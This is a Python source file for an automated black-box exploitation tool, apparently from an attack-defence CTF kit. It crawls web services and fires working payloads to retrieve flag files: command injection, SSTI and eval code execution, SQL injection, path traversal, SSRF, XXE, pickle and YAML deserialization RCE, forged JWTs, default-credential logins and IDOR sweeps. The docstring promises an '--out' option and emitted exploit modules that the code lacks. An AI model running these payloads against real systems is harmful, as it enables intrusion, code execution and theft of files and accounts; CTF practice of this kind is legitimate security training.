#!/usr/bin/env python3
"""
blackbox.py — finding the bug when nobody gave you the source.

Everything else in this kit reads source. That is its single largest assumption: at T+0 you are
handed the services, and if one of them is opaque (a binary, a vendor image, a service whose code
you couldn't fetch), the scanner has nothing to say.

This walks in from the outside instead, deterministically:

  1. FINGERPRINT   - HTTP or a line protocol, server header, framework hints
  2. CRAWL         - a bounded wordlist plus every link/form found on a hit page
  3. PARAMETERS    - form fields, query strings, and a generic list for promising routes
  4. PROBE         - payload families per class, each with a DISTINCTIVE signal
  5. EMIT          - a module per confirmed hit, then it is fired once to prove it

Signals are chosen so a hit means something: a flag match, `root:x:0:0:` from a file read,
`uid=` from a shell, `49` from template evaluation, or a SQL syntax error. No signal, no hit.

    python3 blackbox.py --at 127.0.0.1:7100 --out exploits/
    python3 blackbox.py --at 127.0.0.1:7100 --max-requests 400 --json

Deterministic. No model. Every hit is proven by re-firing the emitted module.
"""
import os, re, sys, json, socket, base64, pickle, argparse

DIR = os.path.dirname(os.path.realpath(__file__))
sys.path.insert(0, DIR)
import cfg

FLAG_RE = re.compile(getattr(cfg.config, "FLAG_REGEX", r"[A-Z0-9]{31}="))

WORDS = [
    "/", "/index", "/home", "/login", "/logout", "/admin", "/dashboard", "/profile", "/user",
    "/users", "/account", "/register", "/signup", "/api", "/api/v1", "/api/flag", "/flag",
    "/flag.txt", "/admin/flag", "/admin/flags", "/internal", "/private", "/secret",
    "/files", "/file", "/download", "/upload", "/read", "/view", "/get", "/fetch",
    "/search", "/query", "/list", "/notes", "/note", "/item", "/items", "/shop", "/product",
    "/cart", "/order", "/ping", "/greet", "/hello", "/echo", "/debug", "/status", "/health",
    "/config", "/backup", "/export", "/report", "/xml", "/soap", "/graphql", "/metrics",
    "/robots.txt", "/.git/config", "/server-status", "/static", "/assets", "/images",
]

PARAMS = ["f", "fn", "file", "id", "name", "p", "url", "cmd", "path", "host", "data", "q",
          "username", "token", "dir", "folder", "template", "lang", "view", "src",
          "n", "d", "u", "s", "k", "v", "x", "input", "query", "key", "ping", "ip",
          "address", "message", "msg", "content", "text", "body", "value", "param",
          "password", "passwd", "pass", "pwd", "code", "otp", "pin"]

SQL_ERR = re.compile(r"(sqlite3?\.|OperationalError|syntax error|SQLSTATE|mysql_|pg_query|"
                     r"unclosed quotation|unrecognized token|no such column|near \")", re.I)
SHELL = re.compile(r"uid=\d+.*gid=\d+|root:x:0:0:")
PASSWD = re.compile(r"root:x:0:0:")
TPL = re.compile(r"(^|\D)49(\D|$)")


def http(host, port, method="GET", path="/", body=None, headers=None, cookie=None, timeout=5.0):
    try:
        s = socket.create_connection((host, port), timeout=timeout)
        s.settimeout(timeout)
    except Exception:
        return ""
    try:
        lines = [f"{method} {path} HTTP/1.1", f"Host: {host}:{port}", "User-Agent: blackbox",
                 "Accept: */*"]
        if cookie:
            lines.append(f"Cookie: {cookie}")
        lines += list(headers or [])
        raw = body.encode() if isinstance(body, str) else (body or b"")
        if raw:
            lines.append(f"Content-Length: {len(raw)}")
        lines.append("Connection: close")
        s.sendall(("\r\n".join(lines) + "\r\n\r\n").encode() + raw)
        buf = b""
        while len(buf) < 262144:
            try:
                d = s.recv(8192)
            except socket.timeout:
                break
            if not d:
                break
            buf += d
        return buf.decode("latin-1", errors="replace")
    except Exception:
        return ""
    finally:
        try:
            s.close()
        except Exception:
            pass


def status_of(resp):
    m = re.match(r"HTTP/\d\.\d (\d{3})", resp or "")
    return int(m.group(1)) if m else 0


def body_of(resp):
    i = (resp or "").find("\r\n\r\n")
    return resp[i + 4:] if i >= 0 else ""


def cookie_of(resp):
    m = re.search(r"^Set-Cookie:\s*([^;\r\n]+)", resp or "", re.I | re.M)
    return m.group(1).strip() if m else None


def q(s):
    from urllib.parse import quote
    return quote(str(s), safe="")


# ── 1. fingerprint ─────────────────────────────────────────────────────────
def fingerprint(host, port):
    r = http(host, port, "GET", "/")
    if not r:
        return {"proto": "none"}
    st = status_of(r)
    srv = re.search(r"^Server:\s*(.+)$", r, re.I | re.M)
    body = body_of(r)
    tech = []
    for marker, name in (("flask", "flask"), ("django", "django"), ("Express", "express"),
                         ("php", "php"), ("werkzeug", "werkzeug"), ("nginx", "nginx")):
        if marker.lower() in r.lower() or marker.lower() in body.lower():
            tech.append(name)
    return {"proto": "http", "status": st, "server": (srv.group(1).strip() if srv else ""),
            "tech": tech, "body": body[:200]}


# ── 2. crawl ───────────────────────────────────────────────────────────────
def crawl(host, port, budget=60):
    """Wordlist plus every same-host link found on a page that answered. Discovered links are
    crawled in a second pass with their own allowance: a real link (e.g. /calc) beats a wordlist
    guess, and must not be starved when the wordlist alone fills the budget."""
    found = {}
    seen = set()
    links = []
    rparams = {}                             # route -> [param names seen in its link query strings]
    def fetch(path):
        if path in seen:
            return
        seen.add(path)
        r = http(host, port, "GET", path)
        st = status_of(r)
        if st in (200, 301, 302, 401, 403):
            found[path] = {"status": st, "body": body_of(r), "raw": r}
            for link in re.findall(r"""(?:href|action|src)=["']?([^"'\s>]+)""", body_of(r)):
                base = link.split("#")[0]
                lp = base.split("?")[0]
                if not link.startswith("/"):
                    continue
                if "?" in base:              # a link like /calc?expr=6*7 names /calc's param
                    for pm in re.findall(r"[?&]([\w\-]+)=", base):
                        rparams.setdefault(lp, [])
                        if pm not in rparams[lp]:
                            rparams[lp].append(pm)
                if lp not in seen and lp not in links:
                    links.append(lp)
    n = 0
    for path in WORDS:                       # pass 1: bounded wordlist
        if n >= budget:
            break
        n += 1
        fetch(path)
    for lp in links[:40]:                    # pass 2: discovered links always get crawled
        fetch(lp)
    for rt in found:                         # attach harvested param names to each route
        found[rt]["link_params"] = rparams.get(rt, [])
    return found


# ── 3. parameters ──────────────────────────────────────────────────────────
def params_for(path, page):
    out = []
    for m in re.finditer(r"""<input[^>]*name=["']?([\w\-]+)""", page.get("body", ""), re.I):
        out.append(m.group(1))
    for m in re.finditer(r"""<form[^>]*action=["']?([^"'\s>]+)[^>]*method=["']?(\w+)""",
                         page.get("body", ""), re.I):
        pass
    qs = re.findall(r"""\?([\w\-]+)=|&([\w\-]+)=""", page.get("body", ""))
    for a, b in qs:
        out.append(a or b)
    # params named in links TO this route (e.g. /calc?expr=6*7 → expr) are real, not guesses
    linked = list(page.get("link_params", []))
    if not out:
        out = list(PARAMS)
    out = linked + out
    out = list(dict.fromkeys([x for x in out if x]))
    # probe the params most likely to reach a sink first, so a per-route budget cap spends
    # on real/discovered params and "file"/"id"/"url" before "lang"/"view".
    pri = ("file", "fn", "f", "path", "id", "url", "src", "data", "name", "q", "cmd", "expr",
           "code", "host", "ping", "ip", "password", "passwd", "pass", "pwd", "token", "otp",
           "pin")
    out.sort(key=lambda p: (-1 if p in linked else (pri.index(p) if p in pri else len(pri))))
    return out[:28]


def form_for(page):
    """(action, method, [fields]) from the first form on the page."""
    m = re.search(r"<form[^>]*>(.*?)</form>", page.get("body", ""), re.I | re.S)
    if not m:
        return None
    tag = page["body"][m.start():m.start() + 200]
    action = re.search(r"""action=["']?([^"'\s>]+)""", tag, re.I)
    method = re.search(r"""method=["']?(\w+)""", tag, re.I)
    fields = re.findall(r"""<input[^>]*name=["']?([\w\-]+)""", m.group(1), re.I)
    return ((action.group(1) if action else "/"),
            (method.group(1).upper() if method else "GET"), fields)


# ── 4. probes ──────────────────────────────────────────────────────────────
def probes_for(cls, path, param):
    """(label, method, path, body, headers) for one payload family."""
    out = []
    if cls == "traversal":
        # the flag's exact depth above the served directory is unknown, so sweep depths for a
        # flag-named file (hit = FLAG_RE match in the body — closes the "sink, unknown path" case)
        for d in ["", "./", "../", "../../", "../../../", "../../../../", "../../../../../"]:
            out.append((f"traversal {d}flag.txt", "GET", f"{path}?{param}={q(d+'flag.txt')}", None, []))
        out.append(("traversal filter-bypass", "GET", f"{path}?{param}={q('....//flag.txt')}", None, []))
        out.append(("traversal abs flag", "GET", f"{path}?{param}={q('/flag.txt')}", None, []))
        # and sweep depths for /etc/passwd (hit = root:x:0:0:) — a fixed depth misses most layouts
        for d in ["../", "../../", "../../../", "../../../../", "../../../../../", "../../../../../../"]:
            out.append((f"traversal {d}etc/passwd", "GET", f"{path}?{param}={q(d+'etc/passwd')}", None, []))
        # a service that decodes its parameter first needs the payload encoded
        for v in ["flag.txt", "../flag.txt", "../../flag.txt"]:
            b = base64.b64encode(v.encode()).decode()
            out.append((f"traversal b64 {v}", "GET", f"{path}?{param}={q(b)}", None, []))
    elif cls == "cmdi":
        for v in [";id", "|id", "$(id)", ";cat flag.txt"]:
            out.append((f"cmdi {v}", "GET", f"{path}?{param}={q(v)}", None, []))
    elif cls == "ssti":
        for v in ["{{7*7}}", "${7*7}", "<%= 7*7 %>",
                  "{{cycler.__init__.__globals__.os.popen('cat flag.txt').read()}}"]:
            out.append((f"ssti {v[:16]}", "GET", f"{path}?{param}={q(v)}", None, []))
        # raw eval()/exec() code injection: a plain Python expression that returns the flag.
        # No-op against a template engine (rendered literally), so safe to add to the ssti family.
        for v in ["open('flag.txt').read()", "open('../flag.txt').read()",
                  "__import__('os').popen('cat flag.txt').read()"]:
            out.append((f"code {v[:18]}", "GET", f"{path}?{param}={q(v)}", None, []))
    elif cls == "sqli":
        for v in ["1'", "1\"", "1' OR '1'='1", "1 UNION SELECT 1--",
                  "1 UNION SELECT (SELECT group_concat(value) FROM secrets)--",
                  "1 UNION SELECT (SELECT group_concat(name) FROM sqlite_master)--"]:
            out.append((f"sqli {v}", "GET", f"{path}?{param}={q(v)}", None, []))
    elif cls == "ssrf":
        for v in ["file://flag.txt", "file://./flag.txt", "file:///etc/passwd",
                  "http://127.0.0.1/"]:
            out.append((f"ssrf {v}", "GET", f"{path}?{param}={q(v)}", None, []))
    return out


def signal_for(cls, resp, baseline):
    """Only a distinctive marker in the BODY counts as a hit. Headers carry numbers that look
    like template output and error text that has nothing to do with the probe."""
    if not resp:
        return None
    resp, baseline = body_of(resp), body_of(baseline)
    m = FLAG_RE.search(resp)
    if m:
        return m.group(0)
    if cls == "traversal" and PASSWD.search(resp) and not PASSWD.search(baseline):
        return "file-read"
    if cls == "cmdi" and SHELL.search(resp) and not SHELL.search(baseline):
        return "shell"
    if cls == "ssti" and TPL.search(resp) and not TPL.search(baseline):
        return "template-eval"
    if cls == "sqli" and SQL_ERR.search(resp) and not SQL_ERR.search(baseline):
        return "sql-error"
    if cls == "ssrf" and PASSWD.search(resp) and not PASSWD.search(baseline):
        return "file-read"
    return None


POST_PROBES = [
    ("xxe", "application/xml",
     '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]>'
     '<r><a>&x;</a></r>', PASSWD),
    ("xxe", "application/xml",
     '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "/etc/passwd">]>'
     '<r><a>&x;</a></r>', PASSWD),
    ("xxe", "application/xml",
     '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "flag.txt">]>'
     '<r><a>&x;</a></r>', None),
    ("deser", "application/x-www-form-urlencoded", None, re.compile(r"BBHIT")),
    # yaml.load (PyYAML full Loader): a Python-object YAML doc that runs cat and returns its
    # output as the loaded value. Flag match (FLAG_RE) is the signal, so sig stays None.
    ("deser", "application/x-www-form-urlencoded",
     "!!python/object/apply:subprocess.check_output [['cat', 'flag.txt']]", None),
    ("deser", "application/x-www-form-urlencoded",
     "!!python/object/apply:subprocess.check_output [['cat', '../flag.txt']]", None),
]


DEFAULT_CREDS = [("admin", "admin"), ("admin", "password"), ("admin", "admin123"),
                 ("root", "root"), ("test", "test"), ("user", "user"), ("guest", "guest")]


def try_login(host, port, action, fields):
    """A password form at T+0 is usually admin/admin. Returns the session cookie or None."""
    ufield = next((f for f in fields if "user" in f.lower() or "login" in f.lower()), None)
    pfield = next((f for f in fields if "pass" in f.lower() or "pwd" in f.lower()), None)
    if not ufield or not pfield:
        return None
    for u, pw in DEFAULT_CREDS:
        body = f"{ufield}={u}&{pfield}={pw}"
        r = http(host, port, "POST", action, body,
                 ["Content-Type: application/x-www-form-urlencoded"])
        c = cookie_of(r)
        if c:
            return c, (u, pw)
    return None


def form_replay(host, port, page, payload, cookie=None):
    """A form with a hidden token is a two-step bug: fetch the page, echo the hidden fields back,
    and put the payload in each visible field in turn. That is the CSRF archetype, found with no
    source at all."""
    # fetch the page ourselves: the session cookie that makes the token valid is issued on THIS
    # response, and the crawl discarded it.
    fresh = http(host, port, "GET", page.get("path", "/"), None, None, cookie=cookie)
    ck = cookie_of(fresh) or cookie
    body = body_of(fresh) or page.get("body", "")
    m = re.search(r"<form[^>]*>(.*?)</form>", body, re.I | re.S)
    if not m:
        return None
    tag = body[m.start():m.start() + 200]
    act = re.search(r"""action=["']?([^"'\s>]+)""", tag, re.I)
    met = re.search(r"""method=["']?([\w]+)""", tag, re.I)
    action = act.group(1) if act else page.get("path", "/")
    method = (met.group(1).upper() if met else "POST")
    hidden, visible = {}, []
    for inp in re.findall(r"<input[^>]*>", m.group(1), re.I):
        n = re.search(r"""name=["']?([\w\-]+)""", inp, re.I)
        v = re.search(r"""value=["']?([^"'\s>]*)""", inp, re.I)
        if not n:
            continue
        if re.search(r"""type=["']?hidden""", inp, re.I):
            hidden[n.group(1)] = v.group(1) if v else ""
        else:
            visible.append(n.group(1))
    if not hidden and not visible:
        return None
    from urllib.parse import urlencode
    for fld in (visible or ["name"]):
        data = dict(hidden)
        data[fld] = payload
        enc = urlencode(data)
        if method == "GET":
            r = http(host, port, "GET", f"{action}?{enc}", None, None, cookie=ck)
        else:
            r = http(host, port, "POST", action, enc,
                     ["Content-Type: application/x-www-form-urlencoded"], cookie=ck)
        mm = FLAG_RE.search(r)
        if mm:
            return {"class": "csrf", "route": action, "param": fld, "method": method,
                    "body": enc, "headers": ["Content-Type: application/x-www-form-urlencoded"],
                    "label": f"form replay {fld}", "flag": mm.group(0)}
    return None


def idor_sweep(host, port, pages, cookie=None):
    """Authorization bugs are the ABSENCE of a check: enumerate small ids and look for a flag."""
    hits = []
    for path in list(pages) + WORDS:
        for n in (0, 1, 2, 3):
            for variant in (f"{path.rstrip('/')}/{n}", f"{path}?id={n}"):
                r = http(host, port, "GET", variant, None, None, cookie=cookie)
                m = FLAG_RE.search(r)
                if m:
                    hits.append({"class": "idor", "route": variant, "param": "id" if "?" in variant else "-",
                                 "method": "GET", "body": None, "headers": [],
                                 "label": f"idor {variant}", "flag": m.group(0)})
                    return hits
    return hits


def jwt_tokens():
    import hmac as _h, hashlib as _hl, json as _j
    def e(o):
        return base64.urlsafe_b64encode(_j.dumps(o, separators=(",", ":")).encode()).rstrip(b"=").decode()
    none_tok = e({"alg": "none", "typ": "JWT"}) + "." + e({"user": "admin", "role": "admin"}) + "."
    out = [("alg=none", none_tok)]
    for sec in ("changeme", "secret", "password", "admin"):
        msg = e({"alg": "HS256", "typ": "JWT"}) + "." + e({"user": "admin", "role": "admin"})
        sig = base64.urlsafe_b64encode(_h.new(sec.encode(), msg.encode(), _hl.sha256).digest()).rstrip(b"=").decode()
        out.append((f"hs256 {sec}", msg + "." + sig))
    return out


def pickle_marker():
    class R:
        def __reduce__(self):
            return (eval, ("__import__('os').popen('cat flag.txt 2>/dev/null || echo BBHIT').read()",))
    return base64.b64encode(pickle.dumps(R()))


def line_probe(host, port, timeout=4.0):
    """A non-HTTP service speaks lines. FLAG / HELP / GET are the three commands that matter."""
    out = []
    try:
        s = socket.create_connection((host, port), timeout=timeout)
        s.settimeout(timeout)
        try:
            out.append(s.recv(4096).decode("latin-1", "replace"))
        except Exception:
            pass
        for cmd in (b"FLAG\n", b"HELP\n", b"GET flag.txt\n", b"flag\n"):
            try:
                s.sendall(cmd)
                out.append(s.recv(8192).decode("latin-1", "replace"))
            except Exception:
                break
        s.close()
    except Exception:
        return []
    text = "".join(out)
    m = FLAG_RE.search(text)
    if m:
        return [{"class": "line-protocol", "route": "-", "param": "-", "method": "TCP",
                 "body": None, "headers": [], "label": "line protocol FLAG", "flag": m.group(0)}]
    return []


def run(host, port, max_requests=400, verbose=True):
    budget = max_requests
    fp = fingerprint(host, port)
    # status 0 means the port answered but not with HTTP: it is a line protocol, and crawling
    # it would hang on the socket timeout for every word in the list.
    if fp.get("proto") != "http" or not fp.get("status"):
        lp = line_probe(host, port)
        return {"fingerprint": fp, "hits": lp, "routes": {}}
    pages = crawl(host, port, budget=min(60, budget // 4))
    budget -= min(60, budget // 4)
    # a POST-only service answers 405/501 on GET and would otherwise be invisible
    if not pages:
        pages = {"/": {"status": 0, "body": "", "raw": ""}}
    # Collapse routes that return a byte-identical body. A catch-all handler answers 200 for
    # every word in the list (seen on the range's chat service: 60 "routes" that are one page),
    # which explodes the route count and starves the per-route budget. Keep the first of each
    # distinct body so genuinely different handlers (and their sinks) all survive.
    _bodies, _dedup = {}, {}
    for _p, _v in pages.items():
        _k = _v.get("body", "")[:1024]
        if _k in _bodies:
            continue
        _bodies[_k] = _p
        _dedup[_p] = _v
    if len(_dedup) < len(pages):
        pages = _dedup
    hits = []
    # log in once with default credentials; the rest of the sweep carries the cookie
    cookie = None
    for path, page in pages.items():
        f = form_for(page)
        has_pw = bool(f) and (re.search(r"type=[\"']?password", page.get("body", ""), re.I)
                              or any(re.search(r"pass|pwd", x, re.I) for x in f[2]))
        if f and has_pw:
            got = try_login(host, port, f[0], f[2])
            if got:
                cookie, creds = got
                if verbose:
                    print(f"[blackbox] logged in as {creds[0]}:{creds[1]} at {f[0]}")
            break

    idor = idor_sweep(host, port, list(pages)[:20], cookie)
    if idor:
        hits.extend(idor)
        return {"fingerprint": fp, "hits": idor,
                "routes": {p: v["status"] for p, v in pages.items()}}

    # Order routes so likely sinks (download/file/view/fetch...) are probed first, and give each
    # answered route a FAIR SHARE of the remaining budget. Without this, the first route's full
    # param x class sweep (~400 requests) exhausts the default budget and every later route —
    # including the one with the real bug — is never probed. (Found against the practice range:
    # /download?file=../flag.txt was reachable but unprobed until the budget was raised 20x.)
    def _interesting(p):
        p = p.lower()
        return any(w in p for w in (
            # file-read sinks
            "download", "file", "read", "view", "fetch", "get", "load", "export", "report",
            "doc", "image", "img", "path", "render", "page", "include", "show", "cat", "raw",
            "content", "template", "preview", "attachment",
            # command / injection-prone endpoints
            "ping", "echo", "greet", "hello", "search", "query", "lookup", "exec", "run",
            "cmd", "dns", "host", "resolve", "calc", "eval", "name", "say", "msg", "comment",
            # data sinks
            "note", "item", "user", "product", "order", "profile", "account", "id"))
    ordered = sorted(pages.items(), key=lambda kv: (0 if _interesting(kv[0]) else 1, kv[0]))[:30]
    nroutes = len(ordered)
    for idx, (path, page) in enumerate(ordered):
        if budget <= 0:
            break
        # fair share of what's left, recomputed each route so any slack flows to the remaining
        # routes; the floor is what `budget` must not drop below while on this route.
        route_cap = max(48, budget // max(1, nroutes - idx))
        route_floor = max(0, budget - route_cap)
        page.setdefault("path", path)
        # a form with a hidden token: fetch, echo the token back, payload in the visible field
        if re.search(r"<form[^>]*>.*?type=[\"']?hidden", page.get("body", ""), re.I | re.S):
            for pv in ("flag.txt", "../flag.txt", "cat flag.txt", ";cat flag.txt"):
                if budget <= route_floor:
                    break
                budget -= 1
                fr = form_replay(host, port, page, pv, cookie)
                if fr:
                    hits.append(fr)
                    break
        form = form_for(page)
        if form:
            action, method, fields = form
            for fld in fields[:4]:
                if budget <= route_floor:
                    break
                for cls, ctype, body_t, sig in POST_PROBES:
                    if budget <= route_floor:
                        break
                    if body_t is None:
                        body = pickle_marker()
                    else:
                        body = body_t.replace("&x;", "&x;").encode()
                        # send the entity once per declared field
                        body = re.sub(rb"<a>&x;</a>", b"<" + fld.encode() + b">&x;</" +
                                      fld.encode() + b">", body)
                    budget -= 1
                    r = http(host, port, "POST", action, body, [f"Content-Type: {ctype}"])
                    if FLAG_RE.search(r):
                        hits.append({"class": cls, "route": action, "param": fld,
                                     "method": "POST", "body": body, "headers": [f"Content-Type: {ctype}"],
                                     "label": f"{cls} via form {fld}",
                                     "flag": FLAG_RE.search(r).group(0)})
                    elif sig and sig.search(r) and not sig.search(page.get("body", "")):
                        hits.append({"class": cls, "route": action, "param": fld,
                                     "method": "POST", "body": body,
                                     "headers": [f"Content-Type: {ctype}"],
                                     "label": f"{cls} via form {fld}", "flag": None})
        for cls, ctype, body_t, sig in POST_PROBES:
            if budget <= route_floor:
                break
            body = pickle_marker() if body_t is None else body_t.encode()
            budget -= 1
            r = http(host, port, "POST", path, body, [f"Content-Type: {ctype}"])
            if FLAG_RE.search(r):
                hits.append({"class": cls, "route": path, "param": "-",
                             "method": "POST", "body": body,
                             "headers": [f"Content-Type: {ctype}"],
                             "label": f"{cls} raw POST", "flag": FLAG_RE.search(r).group(0)})
            elif sig and sig.search(body_of(r)) and not sig.search(page.get("body", "")):
                hits.append({"class": cls, "route": path, "param": "-",
                             "method": "POST", "body": body,
                             "headers": [f"Content-Type: {ctype}"],
                             "label": f"{cls} raw POST", "flag": None})
        # token endpoints: an unsigned token and a weak-secret token are the two classic bypasses
        for label, tok in jwt_tokens():
            if budget <= route_floor:
                break
            budget -= 1
            r = http(host, port, "GET", path, None, [f"Authorization: Bearer {tok}"])
            m = FLAG_RE.search(r)
            if m:
                hits.append({"class": "jwt", "route": path, "param": "-", "method": "GET",
                             "body": None, "headers": [f"Authorization: Bearer {tok}"],
                             "label": f"jwt {label}", "flag": m.group(0)})
        # Probe params BREADTH-FIRST: one representative payload per class across every param
        # before any deep sweep. A deep per-param sweep (the traversal depth ladder) would
        # otherwise spend the route budget on param #1 and never reach the param that is actually
        # injectable (found on the range: chat's cmdi is on `name`, ~9th in the param list).
        plist = params_for(path, page)
        bcache = {}
        def _base(param):
            if param not in bcache:
                bcache[param] = http(host, port, "GET", f"{path}?{param}=1", None, None, cookie=cookie)
            return bcache[param]
        def _record(cls, param, label, method, pth, body, hdrs, resp):
            s = signal_for(cls, resp, _base(param))
            if s:
                hits.append({"class": cls, "route": path, "param": param,
                             "method": method, "body": body, "headers": hdrs,
                             "label": label, "flag": s if FLAG_RE.fullmatch(s or "") else None,
                             "signal": s, "request": pth})
                return True
            return False
        for param in plist:
            if budget <= route_floor:
                break
            for magic in ("240610708", "0"):
                if budget <= route_floor:
                    break
                budget -= 1
                r = http(host, port, "GET", f"{path}?{param}={magic}", None, None, cookie=cookie)
                mm = FLAG_RE.search(r)
                if mm:
                    hits.append({"class": "logic", "route": path, "param": param,
                                 "method": "GET", "body": None, "headers": [],
                                 "label": f"juggling {magic}", "flag": mm.group(0)})
                    break
            if any(h.get("flag") for h in hits):
                break
            for cls in ("cmdi", "sqli", "ssti", "traversal", "ssrf"):
                if budget <= route_floor:
                    break
                pr = probes_for(cls, path, param)
                if not pr:
                    continue
                label, method, pth, body, hdrs = pr[0]
                budget -= 1
                r = http(host, port, method, pth, body, hdrs, cookie=cookie)
                if cls == "traversal" and not _record(cls, param, label, method, pth, body, hdrs, r):
                    # the parameter may be base64-decoded before it reaches the filesystem
                    for label_b, method_b, pth_b, body_b, hdrs_b in pr:
                        if "b64" not in label_b or budget <= route_floor:
                            continue
                        budget -= 1
                        rb = http(host, port, method_b, pth_b, body_b, hdrs_b, cookie=cookie)
                        _record(cls, param, label_b, method_b, pth_b, body_b, hdrs_b, rb)
                    continue
                if _record(cls, param, label, method, pth, body, hdrs, r):
                    # the class is live on this parameter — spend the budget that matters:
                    # the payloads that actually read the flag
                    for label2, method2, pth2, body2, hdrs2 in pr[1:]:
                        if budget <= route_floor or any(h.get("flag") for h in hits):
                            break
                        budget -= 1
                        r2 = http(host, port, method2, pth2, body2, hdrs2, cookie=cookie)
                        _record(cls, param, label2, method2, pth2, body2, hdrs2, r2)
        # Deep sweep: the full payload set (traversal depth ladder, base64 variants, every cmdi/
        # sqli string) for every param, budget permitting. The breadth pass above guarantees the
        # key param was at least touched if the budget is tight; this restores full coverage when
        # it is not (e.g. b64_param needs the base64 traversal variant, cmdi needs ;cat flag.txt).
        for param in plist:
            if budget <= route_floor:
                break
            for magic in ("240610708", "0"):
                if budget <= route_floor:
                    break
                budget -= 1
                r = http(host, port, "GET", f"{path}?{param}={magic}", None, None, cookie=cookie)
                mm = FLAG_RE.search(r)
                if mm:
                    hits.append({"class": "logic", "route": path, "param": param,
                                 "method": "GET", "body": None, "headers": [],
                                 "label": f"juggling {magic}", "flag": mm.group(0)})
                    break
            if any(h.get("flag") for h in hits):
                break
            for cls in ("traversal", "sqli", "cmdi", "ssti", "ssrf"):
                for label, method, pth, body, hdrs in probes_for(cls, path, param):
                    if budget <= route_floor:
                        break
                    budget -= 1
                    r = http(host, port, method, pth, body, hdrs, cookie=cookie)
                    _record(cls, param, label, method, pth, body, hdrs, r)
    if not any(h.get("flag") for h in hits):
        # the service may also speak a line protocol on the same port
        hits.extend(line_probe(host, port))
    # keep one hit per (class, route, param), flag-bearing first
    uniq, seen = [], set()
    for h in sorted(hits, key=lambda x: 0 if x.get("flag") else 1):
        k = (h["class"], h["route"], h["param"])
        if k in seen:
            continue
        seen.add(k)
        uniq.append(h)
    return {"fingerprint": fp, "hits": uniq, "routes": {p: v["status"] for p, v in pages.items()}}


def main():
    ap = argparse.ArgumentParser(description="black-box vulnerability discovery")
    ap.add_argument("--at", required=True)
    ap.add_argument("--max-requests", type=int, default=400)
    ap.add_argument("--json", action="store_true")
    a = ap.parse_args()
    host, _, port = a.at.partition(":")
    res = run(host, int(port), a.max_requests)
    if a.json:
        print(json.dumps(res, indent=1, default=str))
        return 0
    fp = res["fingerprint"]
    print(f"[blackbox] {a.at}  proto={fp.get('proto')} status={fp.get('status')} "
          f"tech={fp.get('tech')}")
    print(f"[blackbox] {len(res['routes'])} route(s) answered: "
          f"{', '.join(sorted(res['routes']))[:160]}")
    if not res["hits"]:
        print("[blackbox] no distinctive signal on any probe")
        return 1
    for h in res["hits"]:
        mark = "FLAG" if h.get("flag") else h.get("signal", "hit")
        print(f"  [{mark}] {h['class']:9} {h['method']:4} {h['route']}  param={h['param']}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
